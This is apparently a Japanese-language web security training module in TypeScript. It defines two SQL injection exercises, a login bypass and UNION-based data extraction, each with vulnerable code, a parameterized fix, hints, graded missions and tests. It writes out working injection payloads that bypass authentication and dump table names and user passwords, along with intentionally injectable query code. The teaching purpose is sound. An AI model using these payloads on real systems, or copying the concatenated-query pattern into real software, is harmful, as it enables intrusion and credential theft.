// SQLインジェクションの演習。ログインの突破と、検索からのデータの引き出し。

import type { Scenario } from "../engine/types";
import {
  ADMIN_PASSWORD,
  ALICE_PASSWORD,
  COMMON_CODE,
  COMMON_CODE_WITHOUT_LOGIN,
  LOGOUT_CODE,
  PRODUCTS,
  SHOP,
  USERS,
  attackerSaw,
  clip,
  fail,
  login,
  pass,
  sessionOf,
} from "./shared";

const LOGIN_BASE = `${COMMON_CODE}
// 開発中の設定のまま公開されていて、エラーの中身が画面に出る
app.set('debug', true);

app.get('/', (req, res) => {
  const user = currentUser(req);
  res.send(page('ツバメ文具店', '<p>文具の通販サイトです。</p>', user));
});

function loginForm(error) {
  return (error ? '<p class="error">' + escapeHtml(error) + '</p>' : '')
    + '<form method="post" action="/login">'
    + '<label>会員名 <input name="name" autocomplete="off"></label>'
    + '<label>パスワード <input name="password" type="password"></label>'
    + '<button>ログイン</button></form>';
}

app.get('/login', (req, res) => {
  res.send(page('ログイン', loginForm(''), null));
});

app.get('/mypage', (req, res) => {
  const user = currentUser(req);
  if (!user) return res.redirect('/login');
  const admin = user.role === 'admin'
    ? '<p class="notice">管理者メニュー: 売上レポート / 会員の一覧</p>'
    : '';
  res.send(page('マイページ',
    '<table><tr><th>会員名</th><td>' + escapeHtml(user.name) + '</td></tr>'
    + '<tr><th>権限</th><td>' + escapeHtml(user.role) + '</td></tr>'
    + '<tr><th>メール</th><td>' + escapeHtml(user.email) + '</td></tr></table>' + admin, user));
});
${LOGOUT_CODE}`;

const LOGIN_VULNERABLE = `// ログインの処理。入力をSQL文に文字列としてつないでいる
app.post('/login', (req, res) => {
  const name = req.body.name || '';
  const password = req.body.password || '';

  const sql = "SELECT id, name, role FROM users WHERE name = '" + name
    + "' AND password = '" + password + "'";
  const rows = db.query(sql);

  if (rows.length === 0) {
    return res.status(401).send(page('ログイン', loginForm('会員名かパスワードが違います'), null));
  }
  req.session.userId = rows[0].id;
  res.redirect('/mypage');
});
`;

const LOGIN_SOLUTION = `// ログインの処理。値はプレースホルダ（?）で渡し、SQL文の形を固定する
app.set('debug', false);

app.post('/login', (req, res) => {
  const name = req.body.name || '';
  const password = req.body.password || '';

  const rows = db.query(
    'SELECT id, name, role FROM users WHERE name = ? AND password = ?',
    [name, password]
  );

  if (rows.length === 0) {
    return res.status(401).send(page('ログイン', loginForm('会員名かパスワードが違います'), null));
  }
  req.session.userId = rows[0].id;
  res.redirect('/mypage');
});
`;

function loggedInAs(state: Parameters<typeof sessionOf>[0]): number | null {
  const session = sessionOf(state, "attacker");
  return typeof session?.userId === "number" ? session.userId : null;
}

/** ログイン中の会員に、その会員の正しい会員名とパスワードでログインしたか */
function loggedInLegitimately(
  state: Parameters<typeof sessionOf>[0],
  userId: number,
): boolean {
  // セッションを作ったのは、最後に通ったログインの要求
  const entry = [...state.network]
    .reverse()
    .find(
      (e) =>
        e.actor === "attacker" &&
        e.request.method === "POST" &&
        new URL(e.request.url).pathname === "/login" &&
        e.response.status >= 300 &&
        e.response.status < 400,
    );
  if (!entry) return false;
  const sent = new URLSearchParams(entry.request.body);
  const user = USERS.find((u) => u.id === userId);
  return (
    user !== undefined &&
    sent.get("name") === user.name &&
    sent.get("password") === user.password
  );
}

export const sqlLogin: Scenario = {
  id: "sql-login",
  title: "ログインを突破する",
  summary:
    "ツバメ文具店のログイン画面。会員名とパスワードをSQL文につないで照合している。あなたはどの会員のパスワードも知らない。",
  sites: [
    {
      origin: SHOP,
      ip: "203.0.113.10",
      label: "ツバメ文具店",
      code: LOGIN_BASE,
      db: { users: USERS },
    },
  ],
  target: SHOP,
  vulnerableCode: LOGIN_VULNERABLE,
  solutionCode: LOGIN_SOLUTION,
  solutionNotes: [
    "SQL文の形を先に固定し、値は ? で後から渡す。値の中に ' や -- があっても、値のまま照合される",
    "エスケープや禁止文字の一覧で防ごうとしない。o'brienのように ' を含む正規の会員名が通らなくなる",
    "エラーの中身を画面に出さない（debugをfalseにする）。SQL文の断片は、攻撃者にとって手がかりになる",
  ],
  actors: ["attacker"],
  startUrl: { attacker: `${SHOP}/login` },
  examples: [
    {
      label: "正規のログイン",
      field: "name",
      value: "alice",
      note: "パスワード欄にsunflower2024を入れると、正しくログインできる",
    },
    {
      label: "' を1つ",
      field: "name",
      value: "'",
      note: "文字列が閉じられずに残り、SQLの構文エラーになる。サーバーの中のSQL文を見る",
    },
    {
      label: "常に真",
      field: "name",
      value: "' OR '1'='1' -- ",
      note: "WHEREの条件が常に成り立ち、表の先頭の会員でログインする",
    },
    {
      label: "照合を消す",
      field: "name",
      value: "admin' -- ",
      note: "パスワードの照合がコメントになり、adminとしてログインする",
    },
  ],
  missions: [
    {
      id: "bypass",
      phase: "attack",
      title: "パスワードを知らないままログインする",
      detail: "誰の会員としてでもよい。マイページが開けば達成",
      hints: [
        "会員名に ' を1つだけ入れて送ると何が起きるか。「サーバーの中」に出るSQL文を見る",
        "入力の ' が、SQL文の文字列を閉じている。閉じた後ろに書いたものはSQLの構文として読まれる",
        "WHEREの条件が常に真になる式を足す。たとえばORの後ろに、必ず成り立つ比較を書く",
        "後ろに残る「' AND password = '...'」は、コメントの記号（-- と半角スペース）で無効にできる",
      ],
      // 正しいパスワードでの正規のログインは数えない
      check: (state) => {
        const userId = loggedInAs(state);
        return userId !== null && !loggedInLegitimately(state, userId);
      },
    },
    {
      id: "admin",
      phase: "attack",
      title: "adminとしてログインする",
      detail: "マイページの権限がadminになれば達成",
      hints: [
        "条件を常に真にすると、表の先頭の行でログインする。狙った会員の行だけを残すにはどうするか",
        "会員名にadminを入れて文字列を閉じ、その後ろのパスワードの照合をコメントで消す",
      ],
      check: (state) => loggedInAs(state) === 1,
    },
    {
      id: "fix",
      phase: "defend",
      title: "入力がSQLの構文にならないように直す",
      detail: "攻撃のテストがすべて止まり、正規のログインが通れば達成",
      hints: [
        "db.queryの第2引数に、値の配列を渡せる",
        "SQL文の中では、値を入れる位置に ? を書く。引用符で囲まない",
      ],
    },
  ],
  tests: [
    {
      id: "or-true",
      kind: "attack",
      label: "条件を常に真にする入力でログインできない",
      run: async (lab) => {
        await login(lab, "attacker", "' OR '1'='1' -- ", "x");
        const state = await lab.state();
        return loggedInAs(state) === null
          ? pass("会員名に ' OR '1'='1' -- を送ったが、ログインできなかった")
          : fail("会員名に ' OR '1'='1' -- を送るとログインできてしまう");
      },
    },
    {
      id: "comment-out",
      kind: "attack",
      label: "パスワードの照合をコメントで消せない",
      run: async (lab) => {
        await login(lab, "attacker", "admin' -- ", "x");
        const state = await lab.state();
        return loggedInAs(state) === null
          ? pass("会員名にadmin' -- を送ったが、ログインできなかった")
          : fail("会員名にadmin' -- を送ると、adminとしてログインできてしまう");
      },
    },
    {
      id: "password-field",
      kind: "attack",
      label: "パスワード欄からも構文を変えられない",
      run: async (lab) => {
        await login(lab, "attacker", "admin", "' OR 'a'='a");
        const state = await lab.state();
        return loggedInAs(state) === null
          ? pass("パスワードに ' OR 'a'='aを送ったが、ログインできなかった")
          : fail("パスワードに ' OR 'a'='aを送るとログインできてしまう");
      },
    },
    {
      id: "backslash",
      kind: "attack",
      label: "' を \\' に置き換えるだけの対策をすり抜けられない",
      run: async (lab) => {
        await login(lab, "attacker", "\\' OR 1=1 -- ", "x");
        const state = await lab.state();
        return loggedInAs(state) === null
          ? pass("会員名に \\' OR 1=1 -- を送ったが、ログインできなかった")
          : fail(
              "会員名に \\' OR 1=1 -- を送るとログインできてしまう。' の前に \\ を足す置き換えは、入力側の \\ で打ち消される",
            );
      },
    },
    {
      id: "error-leak",
      kind: "attack",
      label: "SQLのエラーの中身が画面に出ない",
      run: async (lab) => {
        const result = await login(lab, "attacker", "'", "x");
        return /SqlError|SQL構文エラー|SELECT/.test(result.response.body)
          ? fail(
              `会員名に ' を送ると、応答にSQLのエラーが出る: ${clip(result.response.body.replace(/<[^>]+>/g, " "), 60)}`,
            )
          : pass("会員名に ' を送っても、応答にSQLの断片は出なかった");
      },
    },
    {
      id: "legit-login",
      kind: "legit",
      label: "正しいパスワードでログインできる",
      run: async (lab) => {
        await login(lab, "attacker", "alice", ALICE_PASSWORD);
        const state = await lab.state();
        return loggedInAs(state) === 2
          ? pass("aliceが正しいパスワードでログインできた")
          : fail("aliceが正しいパスワードを入れてもログインできない");
      },
    },
    {
      id: "legit-wrong",
      kind: "legit",
      label: "間違ったパスワードではログインできない",
      run: async (lab) => {
        const result = await login(lab, "attacker", "alice", "wrong-password");
        const state = await lab.state();
        return loggedInAs(state) === null && result.response.status === 401
          ? pass("間違ったパスワードは401で断られた")
          : fail(
              `間違ったパスワードへの応答が想定と違う（ステータス ${result.response.status}）`,
            );
      },
    },
    {
      id: "legit-quote",
      kind: "legit",
      failsWhenVulnerable: true,
      label: "名前に ' を含む会員（o'brien）もログインできる",
      run: async (lab) => {
        const result = await login(lab, "attacker", "o'brien", "shamrock77");
        const state = await lab.state();
        return loggedInAs(state) === 4
          ? pass("o'brienが正しいパスワードでログインできた")
          : fail(
              `o'brienがログインできない（ステータス ${result.response.status}）。' を禁止したり取り除いたりすると、正規の会員が締め出される`,
            );
      },
    },
  ],
  exploit: async (lab) => {
    await login(lab, "attacker", "admin' -- ", "x");
  },
};

// ── 検索からデータを引き出す（UNION） ──

const SEARCH_BASE = `${COMMON_CODE_WITHOUT_LOGIN}
app.set('debug', true);

app.get('/', (req, res) => {
  res.send(page('ツバメ文具店',
    '<form method="get" action="/search"><label>商品を探す <input name="q"></label><button>検索</button></form>',
    null));
});

function resultTable(rows) {
  if (rows.length === 0) return '<p>該当する商品はありません。</p>';
  return '<table><tr><th>商品名</th><th>価格</th></tr>'
    + rows.map(r => '<tr><td>' + escapeHtml(r.name) + '</td><td>' + escapeHtml(r.price) + '</td></tr>').join('')
    + '</table>';
}

function searchForm(q) {
  return '<form method="get" action="/search"><label>商品を探す <input name="q" value="' + escapeHtml(q) + '"></label><button>検索</button></form>';
}
`;

const SEARCH_VULNERABLE = `// 商品の検索。検索語をLIKEの中に文字列としてつないでいる
app.get('/search', (req, res) => {
  const q = req.query.q || '';

  const sql = "SELECT name, price FROM products WHERE name LIKE '%" + q + "%'";
  const rows = db.query(sql);

  res.send(page('検索結果', searchForm(q) + resultTable(rows), null));
});
`;

const SEARCH_SOLUTION = `// 商品の検索。検索語は値として渡す。% はSQL文ではなく値の側に付ける
app.set('debug', false);

app.get('/search', (req, res) => {
  const q = req.query.q || '';

  const rows = db.query(
    'SELECT name, price FROM products WHERE name LIKE ?',
    ['%' + q + '%']
  );

  res.send(page('検索結果', searchForm(q) + resultTable(rows), null));
});
`;

export const sqlUnion: Scenario = {
  id: "sql-union",
  title: "検索から会員の表を引き出す",
  summary:
    "ツバメ文具店の商品検索。検索語をSQL文につないでいる。画面に出るのは商品の表だが、同じデータベースに会員の表もある。",
  sites: [
    {
      origin: SHOP,
      ip: "203.0.113.10",
      label: "ツバメ文具店",
      code: SEARCH_BASE,
      db: { products: PRODUCTS, users: USERS },
    },
  ],
  target: SHOP,
  vulnerableCode: SEARCH_VULNERABLE,
  solutionCode: SEARCH_SOLUTION,
  solutionNotes: [
    "LIKEの検索でも同じ。SQL文には ? だけを書き、前後の % は値の側に付ける",
    "UNIONで別の表を足されるのは、入力がSQLの構文として読まれるから。値として渡せば、検索語の一部として扱われる",
  ],
  actors: ["attacker"],
  startUrl: { attacker: `${SHOP}/` },
  examples: [
    {
      label: "正規の検索",
      field: "q",
      value: "ノート",
      note: "名前にノートを含む商品が出る",
    },
    {
      label: "' を1つ",
      field: "q",
      value: "'",
      note: "SQLの構文エラーになる。エラーの中身が画面に出ていることも確かめる",
    },
    {
      label: "表の名前",
      field: "q",
      value: "' UNION SELECT table_name, 0 FROM information_schema.tables -- ",
      note: "商品の表の下に、データベースの表の名前が足される",
    },
    {
      label: "列の名前",
      field: "q",
      value:
        "' UNION SELECT column_name, 0 FROM information_schema.columns WHERE table_name = 'users' -- ",
      note: "usersの列の名前が出る",
    },
    {
      label: "会員の表",
      field: "q",
      value: "' UNION SELECT name, password FROM users -- ",
      note: "商品名と価格の列に、会員名とパスワードが出る",
    },
  ],
  missions: [
    {
      id: "tables",
      phase: "attack",
      title: "データベースにある表の名前を画面に出す",
      detail: "検索結果の表に、商品以外の表の名前（users）が出れば達成",
      hints: [
        "検索語に ' を入れて、SQL文がどう組み立てられるかを見る",
        "UNION SELECTを使うと、元のSELECTの結果の下に、別のSELECTの結果を足せる。列の数は元と同じ（2列）にする",
        "表の名前はinformation_schema.tablesのtable_name列に入っている",
        "後ろに残る %' はコメントで消す。例: ' UNION SELECT table_name, 0 FROM information_schema.tables -- ",
      ],
      check: (state) =>
        state.network.some(
          (e) =>
            e.actor === "attacker" &&
            e.request.url.includes("/search") &&
            /<td>users<\/td>/.test(e.response.body),
        ),
    },
    {
      id: "dump",
      phase: "attack",
      title: "adminのパスワードを画面に出す",
      detail: "検索結果の表にadminのパスワードが出れば達成",
      hints: [
        "usersの列の名前はinformation_schema.columnsで調べられる（table_nameとcolumn_nameの2列）",
        "商品名の列と価格の列に、usersのnameとpasswordを当てはめる",
      ],
      check: (state) => attackerSaw(state, ADMIN_PASSWORD),
    },
    {
      id: "fix",
      phase: "defend",
      title: "検索語がSQLの構文にならないように直す",
      detail: "攻撃のテストがすべて止まり、正規の検索が通れば達成",
      hints: [
        "LIKEの右側も ? にできる",
        "部分一致の % は、渡す値のほうに付ける",
      ],
    },
  ],
  tests: [
    {
      id: "union-users",
      kind: "attack",
      label: "UNIONで会員の表を足せない",
      run: async (lab) => {
        const q = "' UNION SELECT name, password FROM users -- ";
        const result = await lab.navigate(
          "attacker",
          `${SHOP}/search?q=${encodeURIComponent(q)}`,
        );
        return result.response.body.includes(ADMIN_PASSWORD)
          ? fail(
              "検索語にUNION SELECT name, password FROM usersを足すと、会員のパスワードが表に出る",
            )
          : pass("UNION SELECTを足した検索語を送ったが、会員の表は出なかった");
      },
    },
    {
      id: "union-schema",
      kind: "attack",
      label: "表の一覧を引き出せない",
      run: async (lab) => {
        const q =
          "zzz' UNION SELECT table_name, 0 FROM information_schema.tables -- ";
        const result = await lab.navigate(
          "attacker",
          `${SHOP}/search?q=${encodeURIComponent(q)}`,
        );
        return /<td>users<\/td>/.test(result.response.body)
          ? fail("information_schema.tablesをUNIONで足すと、表の名前が出る")
          : pass(
              "information_schemaを足した検索語を送ったが、表の名前は出なかった",
            );
      },
    },
    {
      id: "error-leak",
      kind: "attack",
      label: "SQLのエラーの中身が画面に出ない",
      run: async (lab) => {
        const result = await lab.navigate(
          "attacker",
          `${SHOP}/search?q=${encodeURIComponent("'")}`,
        );
        return /SqlError|SQL構文エラー/.test(result.response.body)
          ? fail("検索語に ' を送ると、応答にSQLのエラーが出る")
          : pass("検索語に ' を送っても、SQLのエラーは出なかった");
      },
    },
    {
      id: "legit-search",
      kind: "legit",
      label: "部分一致の検索が動く",
      run: async (lab) => {
        const result = await lab.navigate(
          "attacker",
          `${SHOP}/search?q=${encodeURIComponent("ノート")}`,
        );
        const body = result.response.body;
        return body.includes("方眼ノートA5") &&
          body.includes("ノート用しおり") &&
          !body.includes("万年筆")
          ? pass("「ノート」で検索すると、名前にノートを含む2件だけが出た")
          : fail(
              "「ノート」で検索した結果が想定と違う（方眼ノートA5と ノート用しおり の2件が出るはず）",
            );
      },
    },
    {
      id: "legit-empty",
      kind: "legit",
      failsWhenVulnerable: true,
      label: "' を含む検索語でもエラーにならない",
      run: async (lab) => {
        const result = await lab.navigate(
          "attacker",
          `${SHOP}/search?q=${encodeURIComponent("o'brien")}`,
        );
        return result.response.status === 200 &&
          result.response.body.includes("該当する商品はありません")
          ? pass("o'brienで検索すると、0件として表示された")
          : fail(
              `o'brien で検索するとステータス ${result.response.status} になる。' を含む検索語も、ただの文字として探せる必要がある`,
            );
      },
    },
  ],
  exploit: async (lab) => {
    for (const q of [
      "' UNION SELECT table_name, 0 FROM information_schema.tables -- ",
      "' UNION SELECT name, password FROM users -- ",
    ]) {
      await lab.navigate(
        "attacker",
        `${SHOP}/search?q=${encodeURIComponent(q)}`,
      );
    }
  },
};
